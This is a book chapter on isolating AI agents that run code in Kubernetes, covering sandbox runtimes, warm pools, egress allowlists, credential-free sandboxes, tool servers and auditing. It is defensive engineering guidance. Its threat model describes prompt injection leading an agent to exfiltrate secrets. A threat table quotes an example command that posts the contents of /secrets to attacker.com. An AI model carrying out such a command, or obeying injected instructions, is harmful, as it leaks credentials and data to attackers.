# Chapter 22 — Isolated Environments for AI Agents at Scale

> **Objective:** run AI agents that execute code, call tools and browse the internet — thousands
> of concurrent sessions — without any one of them becoming a breach. This is not the MLOps
> problem of Chapter 17. It is a **sandboxing and egress problem** with a scheduling problem
> attached.

---

## 22.1 Why agent workloads are a different shape

An agent writes code at runtime and runs it. Nobody reviewed that code. Nobody can review it,
because it did not exist until a moment ago.

```mermaid
flowchart LR
    subgraph NORM["Normal workload"]
        C1["Code reviewed"] --> B1["Built + scanned + signed"] --> D1["Deployed"] --> R1["Runs exactly what you shipped"]
    end
    subgraph AGENT["Agent workload"]
        P["Prompt<br/>(often containing content<br/>from the internet)"] --> M["Model"] --> G["Code generated<br/>at runtime"] --> R2["EXECUTED IMMEDIATELY"]
    end
```

| Assumption from the rest of this book | Why agents break it |
|---|---|
| Admission control reviews what runs (Ch. 10 §10.3) | The container image is fine. **The code it runs arrives later, over the wire** |
| Image signing proves provenance (Ch. 10 §10.4) | Signing the sandbox image says nothing about what executes inside it |
| Tenants are organisations you have a contract with (Ch. 9) | The "tenant" is **one session**, possibly driven by a web page the agent read |
| Workloads are long-lived and predictable | Sessions last 10 seconds to 2 hours, arrive in bursts, and are impossible to forecast |
| NetworkPolicy is a blast-radius control | Here **egress control is the primary security boundary**, not a secondary one |

> **The closest existing analogue is a CI runner** — untrusted code on shared infrastructure.
> Agents are harder: they are non-deterministic, they *want* internet access, they hold
> credentials to do useful work, and their instructions can be influenced by whatever they read.

---

## 22.2 The threat model

The central problem is the **confused deputy**: the agent has legitimate authority, and an
attacker supplies instructions that cause it to use that authority on their behalf.

```mermaid
flowchart TB
    WEB["Attacker-controlled content<br/>web page · PDF · email · issue comment · repo README"]
    WEB -->|"agent reads it as part of its task"| AG["Agent<br/>(holds real credentials)"]
    AG -->|"follows the injected instruction"| ACT["Privileged action<br/>read secret · query database · call internal API"]
    ACT --> EX["Exfiltrate<br/>POST to attacker URL · DNS tunnel · commit to a public repo"]
    AG -.->|"or"| CODE["Generate and execute<br/>malicious code in the sandbox"]
    CODE --> ESC["Container escape · lateral movement · crypto-mining"]
```

| Threat | Realistic path | Primary control |
|---|---|---|
| **Untrusted code execution** | The agent writes and runs whatever it decides to | **Sandboxed runtime** (§22.3) |
| **Prompt injection → privileged action** | Instructions hidden in retrieved content | **Credentials outside the sandbox** (§22.7), human approval for destructive actions |
| **Data exfiltration** | `curl attacker.com -d "$(cat /secrets)"`, or DNS tunnelling | **Default-deny egress + domain allowlist** (§22.6) |
| **Cloud credential theft** | Reach the metadata endpoint, assume the node role | Block IMDS (Ch. 21 §21.3); no node-role permissions |
| **Cluster lateral movement** | Reach the API server or another namespace | No SA token; deny all cluster-internal egress |
| **Resource abuse** | Infinite loop, fork bomb, mining | Hard limits + **wall-clock timeout** (§22.5) |
| **Cross-session contamination** | Session B reads session A's files or memory | One sandbox per session, destroyed after use |
| **Supply chain inside the sandbox** | The agent `pip install`s a malicious package | Package-registry allowlist; pre-baked toolchains |

> **Treat every model output as untrusted input.** This is the agent-era restatement of Ch. 10's
> threat model: the model is not an attacker, but it is a channel an attacker can speak through.
> Anything the model emits — code, a tool call, a URL, a SQL fragment — gets validated before it
> reaches anything privileged.

---

## 22.3 The isolation ladder for sandboxes

Chapter 9 §9.7 introduced sandboxed runtimes. For agents, the choice is forced rather than
optional.

| Level | Isolation | Start time | Verdict for agents |
|---|---|---|---|
| **runc** (normal container) | Namespaces + cgroups + seccomp, **shared kernel** | ~100 ms | **Not sufficient.** One kernel CVE and every session is compromised |
| **runc + user namespaces** (`hostUsers: false`) | Root in container ≠ root on host | ~100 ms | Necessary, not sufficient. Use it everywhere regardless |
| **gVisor** (`runsc`) | User-space kernel intercepts syscalls | ~150–300 ms | **Good default.** Large syscall-attack-surface reduction at modest cost |
| **Kata / Firecracker microVM** | A real VM per sandbox, own kernel | ~125–500 ms | **Strongest.** The right answer when sessions are genuinely hostile |
| Dedicated node pool | No co-residency with your own workloads | — | Combine with any of the above |
| **Separate cluster / separate AWS account** | No shared control plane, no shared IAM | — | For agents executing customer-supplied code |

```yaml
apiVersion: node.k8s.io/v1
kind: RuntimeClass
metadata: { name: agent-sandbox }
handler: runsc
overhead:
  podFixed: { cpu: "100m", memory: "192Mi" }     # scheduler accounts for it (Ch. 16 §16.4 pattern)
scheduling:
  nodeSelector: { workload: agent-sandbox }
  tolerations:
  - { key: workload, operator: Equal, value: agent-sandbox, effect: NoSchedule }
```

**Enforce it — do not rely on the manifest being correct.** A sandbox pod that silently falls
back to `runc` because someone omitted `runtimeClassName` is the whole control gone:

```yaml
apiVersion: admissionregistration.k8s.io/v1
kind: ValidatingAdmissionPolicy
metadata: { name: require-sandbox-runtime }
spec:
  failurePolicy: Fail
  matchConstraints:
    resourceRules:
    - { apiGroups: [""], apiVersions: ["v1"], operations: ["CREATE"], resources: ["pods"] }
  validations:
  - expression: "has(object.spec.runtimeClassName) && object.spec.runtimeClassName == 'agent-sandbox'"
    message: "Pods in agent-session namespaces must use the agent-sandbox RuntimeClass."
  - expression: "object.spec.?hostUsers.orValue(true) == false"
    message: "Agent sandboxes must run with user namespaces (hostUsers: false)."
  - expression: "!object.spec.?automountServiceAccountToken.orValue(true)"
    message: "Agent sandboxes must not mount a ServiceAccount token."
```

---

## 22.4 Sandbox lifecycle and the cold-start problem

The engineering problem is **start latency at burst scale**. A user typing into a chat box will
not wait 30 seconds for a pod to schedule, pull an image and boot a runtime.

```mermaid
flowchart TB
    REQ["Session requested"] --> POOL{"Warm sandbox<br/>available?"}
    POOL -->|"yes"| CLAIM["Claim from pool<br/>~50-200 ms"]
    POOL -->|"no"| COLD["Cold start<br/>schedule + boot: 1-30 s"]
    CLAIM --> RUN["Session runs<br/>(hard wall-clock cap)"]
    COLD --> RUN
    RUN --> END{"Finished, idle,<br/>or timed out?"}
    END --> DESTROY["DESTROY — never reuse.<br/>Pod deleted, volume discarded"]
    DESTROY --> REFILL["Pool controller refills asynchronously"]
    REFILL --> POOL
```

**Warm pools are the answer**, and they are Chapter 7 §7.9's balloon-pod pattern applied to
sessions: keep N pre-booted sandboxes idle, hand one out on request, refill in the background.
You are explicitly paying for idle capacity to buy latency — the same honest trade as
availability headroom.

| Lever | Effect on start latency |
|---|---|
| **Warm pool sized to p95 burst** | The dominant lever. Turns seconds into milliseconds |
| **Pre-baked toolchain image** on the node (no pull at session start) | Removes the largest variable term (Ch. 21 §21.4.2) |
| microVM **snapshot/restore** rather than cold boot | Sub-second resume, where your runtime supports it |
| Node-level warm capacity (balloon pods) | Avoids waiting on EC2 provisioning (Ch. 8 §8.1) |
| Smaller sandbox images | Faster everything |

**Rules for the lifecycle:**

1. **One sandbox per session. Never reuse.** Reuse means session B can read session A's files,
   environment, process memory and cached credentials. Destroy and recreate — it is cheap
   compared to the alternative.
2. **Everything is ephemeral.** `emptyDir` with a `sizeLimit`, no PVCs, no host mounts.
3. **A hard wall-clock cap**, enforced outside the sandbox (§22.5). An agent loop will otherwise
   run until someone notices the bill.
4. **Reap aggressively** on idle — no tool call or output for N minutes means the session is
   abandoned.
5. **Destruction must be guaranteed**, not best-effort. A controller reconciling session state
   (Ch. 15) beats a `defer` in application code that never runs when the orchestrator crashes.

---

## 22.5 Resource control

```yaml
apiVersion: v1
kind: Pod
metadata:
  labels: { app: agent-sandbox, session: "abc123" }
  annotations: { session.corp.io/expires-at: "2026-10-28T14:32:00Z" }
spec:
  runtimeClassName: agent-sandbox
  hostUsers: false
  automountServiceAccountToken: false            # NO cluster identity (§22.7)
  activeDeadlineSeconds: 1800                    # hard 30-minute wall clock, enforced by kubelet
  restartPolicy: Never                           # a crashed sandbox is a finished session
  securityContext:
    runAsNonRoot: true
    runAsUser: 65534
    seccompProfile: { type: RuntimeDefault }
  containers:
  - name: sandbox
    image: registry.corp.com/agent/sandbox@sha256:...
    resources:
      requests: { cpu: "500m", memory: 1Gi, ephemeral-storage: 1Gi }
      limits:   { cpu: "2",    memory: 1Gi, ephemeral-storage: 4Gi }   # CPU limit: YES here
    securityContext:
      allowPrivilegeEscalation: false
      readOnlyRootFilesystem: true
      capabilities: { drop: ["ALL"] }
    volumeMounts:
    - { name: work, mountPath: /workspace }
  volumes:
  - name: work
    emptyDir: { sizeLimit: 4Gi }
```

> **This is the one place where Chapter 7 §7.2's "omit CPU limits" is wrong.** That advice
> assumes cooperative workloads sharing a node. Here a session may be actively hostile, and
> predictability for the neighbours beats throughput for the attacker. **Set CPU limits on agent
> sandboxes.**

| Control | Setting | Prevents |
|---|---|---|
| `activeDeadlineSeconds` | 30 min or less | The agent loop that never terminates |
| CPU limit | Hard cap | Mining, neighbours starved |
| Memory `request == limit` | Deterministic OOM | Node-level eviction of other sessions |
| `ephemeral-storage` limit + `emptyDir.sizeLimit` | Both | Filling the node's disk (Ch. 9 §9.5) |
| kubelet `podPidsLimit` | e.g. 1024 | **Fork bombs** |
| ResourceQuota per tenant namespace | Pod count, total CPU/memory | One customer consuming the whole fleet |
| Concurrency quota per tenant | Application-level | Queue rather than melt |

**Cost control is a security control here.** A runaway agent loop burning tokens and CPU is
indistinguishable from an attack, and both are stopped by the same wall-clock cap plus a
per-session budget.

---

## 22.6 Egress — the primary boundary

For agent workloads, **egress control does more security work than everything else combined.**
If the sandbox cannot reach the attacker, exfiltration fails even when injection succeeds.

```mermaid
flowchart LR
    SB["Sandbox pod<br/>no cluster identity"]
    NP["NetworkPolicy:<br/>default-deny egress"]
    DNS["Controlled DNS resolver<br/>(logged, no DoH)"]
    PROXY["Egress proxy (explicit)<br/>domain allowlist · TLS inspection or SNI filtering · full audit"]
    NET["Internet (allowlisted domains only)"]
    SB --> NP --> DNS
    SB --> PROXY --> NET
    NP -.->|"DENIED"| K8S["kube-apiserver"]
    NP -.->|"DENIED"| IMDS["169.254.169.254"]
    NP -.->|"DENIED"| INT["Internal services · other namespaces · databases"]
```

```yaml
# 1. Deny everything.
apiVersion: networking.k8s.io/v1
kind: NetworkPolicy
metadata: { name: sandbox-default-deny, namespace: agent-sessions }
spec:
  podSelector: { matchLabels: { app: agent-sandbox } }
  policyTypes: [Ingress, Egress]
---
# 2. Allow ONLY the controlled resolver and the egress proxy. Nothing else.
apiVersion: networking.k8s.io/v1
kind: NetworkPolicy
metadata: { name: sandbox-egress, namespace: agent-sessions }
spec:
  podSelector: { matchLabels: { app: agent-sandbox } }
  policyTypes: [Egress]
  egress:
  - to: [{ namespaceSelector: { matchLabels: { kubernetes.io/metadata.name: egress-system } },
           podSelector: { matchLabels: { app: egress-proxy } } }]
    ports: [{ protocol: TCP, port: 3128 }]
  - to: [{ namespaceSelector: { matchLabels: { kubernetes.io/metadata.name: egress-system } },
           podSelector: { matchLabels: { app: sandbox-dns } } }]
    ports: [{ protocol: UDP, port: 53 }, { protocol: TCP, port: 53 }]
```

Plus an **AdminNetworkPolicy** (Ch. 9 §9.4) that the session namespace cannot override, denying
the metadata endpoint and all RFC1918 destinations.

### Why a proxy and not an IP allowlist

| Approach | Problem |
|---|---|
| IP allowlist | CDN IPs change constantly; one shared IP serves thousands of sites. Unmaintainable and leaky |
| **Domain allowlist at an explicit proxy** | **Correct granularity.** Allow `pypi.org`, `github.com`, `api.corp.com` — nothing else |
| No egress at all | Most secure, and kills the use case for any agent that must research or install |

**Make the proxy explicit, not transparent** (`HTTPS_PROXY` in the sandbox, with direct egress
blocked by policy). A transparent proxy invites bypass attempts; an explicit one plus
default-deny means anything not going through the proxy simply fails.

**Close the side channels:**

| Channel | Control |
|---|---|
| DNS exfiltration (data in subdomains) | Controlled resolver, allowlisted domains, **query logging and length alerting** |
| DNS-over-HTTPS | Blocked by the domain allowlist — DoH endpoints are not on it |
| Raw IP connections | Default-deny egress; only the proxy is reachable |
| Package registries | Pull-through mirror only; **no direct registry access** |
| Agent writing to a public repo | `github.com` allowlisting is coarse — **scope git credentials** (§22.7), do not rely on the network layer |

**Log every allowed request.** Proxy logs are the agent's outbound audit trail and the first
place you look after an incident (§22.9).

---

## 22.7 Identity: the sandbox holds nothing

> **The single most important architectural decision in this chapter: credentials never enter
> the sandbox.**

```mermaid
flowchart LR
    SB["Sandbox<br/>no credentials · no SA token · no cloud role"]
    TS["Tool server<br/>holds credentials · enforces policy · validates arguments"]
    POL["Policy engine<br/>per-session scope · rate limits · approval rules"]
    EXT["Database · internal API · cloud · SaaS"]
    HUM["Human approval<br/>for destructive actions"]
    SB -->|"signed tool call<br/>(session-scoped token)"| TS
    TS --> POL
    POL -->|"allowed"| EXT
    POL -->|"requires approval"| HUM --> EXT
    POL -.->|"denied + logged"| SB
```

If the agent needs to query a database, it does **not** get a database credential. It calls a
tool server that holds the credential, checks that *this session* is allowed that query, applies
rate limits, and returns only the result.

| Rule | Why |
|---|---|
| **No ServiceAccount token** in the sandbox | Otherwise the agent can talk to the API server |
| **No cloud role** on the sandbox pod | Chapter 21 §21.3's IMDS blocking is mandatory, not optional |
| **No long-lived secrets in env or files** | The agent will read them; injected instructions will exfiltrate them |
| Tool calls carry a **session-scoped, short-lived token** | Authorisation is per session, revocable instantly |
| **Validate every tool argument server-side** | Model output is untrusted input (§22.2). Never interpolate it into SQL, shell, or a URL |
| **Human-in-the-loop for destructive or irreversible actions** | Deleting data, moving money, sending external email, deploying |
| Per-session **authorisation scope** | A session doing research cannot reach the billing API |

This is Chapter 11's workload identity, pushed one layer out: **the tool server is the workload
with an identity; the sandbox is an untrusted client of it.**

---

## 22.8 Tool servers at scale

The tool layer becomes a production service with its own SLO, and it is now in your request
path (Ch. 13 §13.3).

| Concern | Treatment |
|---|---|
| **Authorisation** | Per session, per tool, per resource — not a single shared service account |
| **Argument validation** | Strict schemas; reject rather than coerce. This is your injection boundary |
| **Rate limiting** | Per session **and** per tenant. An agent in a loop will hammer a tool thousands of times |
| **Timeouts and circuit breakers** | Ch. 13 §13.5 — a slow tool must not wedge every session |
| **Idempotency** | Agents retry. Make write tools idempotent or they will double-charge someone |
| **Audit** | Every call: session, tool, arguments, decision, result size, latency |
| **Blast radius** | Scope tools narrowly. `run_sql(query)` is a liability; `get_order_status(order_id)` is a tool |

> **Design tools as narrow verbs, not general capabilities.** The difference between
> `execute_sql` and `get_order_status` is the difference between an injected instruction
> exfiltrating your database and it returning one order status. Narrow tools are the single
> most effective mitigation for prompt injection, because they bound what a successful injection
> can *do*.

---

## 22.9 Observability and audit

Chapter 12 applies; agents add requirements that are closer to security audit than to telemetry.

| Signal | Why |
|---|---|
| **Every tool call** with arguments and decision | The agent's action log — the primary forensic artefact |
| **Every egress request** from the proxy | Where data could have gone |
| Session lifecycle: create, claim, destroy, reason | Detect sandboxes that are not being reaped |
| Wall-clock and CPU per session | Runaway loops; cost attribution |
| Token/inference cost per session | Cost control and abuse detection |
| **Runtime detection inside the sandbox** (Falco/Tetragon, Ch. 10 §10.9) | Escape attempts, unexpected binaries, mining |
| Denied-request rate per session | A session hitting many denials is either broken or probing |

```promql
# Sandboxes that outlived their deadline — the reaper is failing
count(kube_pod_status_phase{namespace="agent-sessions",phase="Running"}
      * on(pod) group_left() (time() - kube_pod_start_time > 1800))

# Egress denial spikes — injection probing or a broken allowlist
sum by (session) (rate(egress_proxy_requests_total{decision="deny"}[5m]))

# Sessions by cost, to catch loops early
topk(10, sum by (session) (agent_session_cost_usd))
```

**Retain enough to reconstruct a session.** When something goes wrong, the question is "what did
the agent actually do, and with whose authority?" — answerable only from tool-call logs plus
proxy logs plus the session's resource timeline. Apply Ch. 12's rules about PII: agent inputs and
outputs routinely contain customer data, so redact at the agent and set retention deliberately.

---

## 22.10 Reference architecture

```mermaid
flowchart TB
    USER["User / calling application"]
    subgraph CTRL["Control plane for sessions (your trusted code)"]
        ORCH["Session orchestrator<br/>+ pool controller (an operator, Ch. 15)"]
        POLICY["Policy / authz<br/>per-session scope, quotas, approvals"]
        TOOLS["Tool servers<br/>hold all credentials"]
    end
    subgraph FLEET["Sandbox fleet — dedicated nodes, separate account"]
        WARM["Warm pool of pre-booted sandboxes"]
        S1["session-abc<br/>gVisor · no creds · no SA token"]
        S2["session-def"]
    end
    subgraph EGRESS["egress-system namespace"]
        DNSR["Controlled resolver"]
        PROXY["Domain-allowlist proxy"]
    end
    AUDIT[("Audit store<br/>tool calls · egress · lifecycle")]
    USER --> ORCH --> WARM --> S1 & S2
    S1 -->|"tool call, session token"| TOOLS --> POLICY
    S1 --> PROXY --> INET["Allowlisted internet"]
    S1 --> DNSR
    TOOLS --> AUDIT
    PROXY --> AUDIT
    ORCH --> AUDIT
```

**The trust boundary is the sandbox edge.** Everything inside is untrusted; everything the
sandbox reaches must authorise it per session. Run the fleet on dedicated nodes (Ch. 9 §9.6),
and for customer-supplied code, in a **separate cluster and separate cloud account** — the
blast radius of a sandbox escape should be "the sandbox fleet", not "production".

---

## 22.11 Anti-patterns

| Anti-pattern | Consequence |
|---|---|
| Plain `runc` containers as the sandbox | One kernel CVE compromises every concurrent session |
| Reusing sandboxes between sessions | Cross-session data leakage — files, env, memory, caches |
| Giving the sandbox a ServiceAccount token | The agent can reach the API server |
| Cloud credentials or API keys in the sandbox environment | Injection turns directly into exfiltration |
| Allowing unrestricted egress "because the agent needs the internet" | Removes the primary control; exfiltration becomes trivial |
| IP-based egress allowlists | Unmaintainable with CDNs; leaky by construction |
| Broad tools (`execute_sql`, `run_shell`, `http_request`) | A successful injection inherits full capability |
| Interpolating model output into SQL/shell/URLs | Classic injection, new delivery mechanism |
| No wall-clock cap | Agent loops run until the bill is noticed |
| Trusting the model to refuse | Prompt-level safety is defence in depth, **never the boundary** |
| Omitting CPU limits (per Ch. 7) | That advice assumes cooperative workloads. These are not |
| Cold-starting every session | Users wait seconds; you over-provision to compensate |
| Logging raw prompts and outputs indefinitely | PII and secrets accumulate in your log store |

---

## 22.12 Chapter checklist

- [ ] Sandboxes run under gVisor or a microVM runtime — **never plain `runc`**.
- [ ] `hostUsers: false`, `runAsNonRoot`, all capabilities dropped, `readOnlyRootFilesystem`.
- [ ] RuntimeClass and no-token requirements **enforced by admission policy**, not convention.
- [ ] One sandbox per session; destruction guaranteed by a reconciling controller.
- [ ] Warm pool sized to p95 burst; pre-baked images; cold-start latency measured.
- [ ] `activeDeadlineSeconds`, CPU limits, memory `request == limit`, ephemeral-storage limits, `podPidsLimit`.
- [ ] Per-tenant concurrency and resource quotas.
- [ ] **Default-deny egress**; only a controlled resolver and an explicit domain-allowlist proxy reachable.
- [ ] Metadata endpoint, API server, internal services and RFC1918 denied by AdminNetworkPolicy.
- [ ] Package installs go through a mirror, not the public internet.
- [ ] DNS queries logged; DoH blocked; exfiltration patterns alerted.
- [ ] **No credentials of any kind inside the sandbox.**
- [ ] Tool servers hold credentials, validate arguments strictly, and authorise per session.
- [ ] Tools are narrow verbs; destructive actions require human approval.
- [ ] Rate limits per session and per tenant; tools are idempotent.
- [ ] Every tool call and every egress request is audited and retained.
- [ ] Runtime detection active inside sandbox nodes.
- [ ] Per-session cost tracked; runaway loops alert.
- [ ] Sandbox fleet on dedicated nodes; separate cluster/account for customer-supplied code.
- [ ] An escape has been tested against, and the blast radius is documented.

**Next:** [Appendix A — Reference Architectures and Sizing](A-reference-architectures.md)
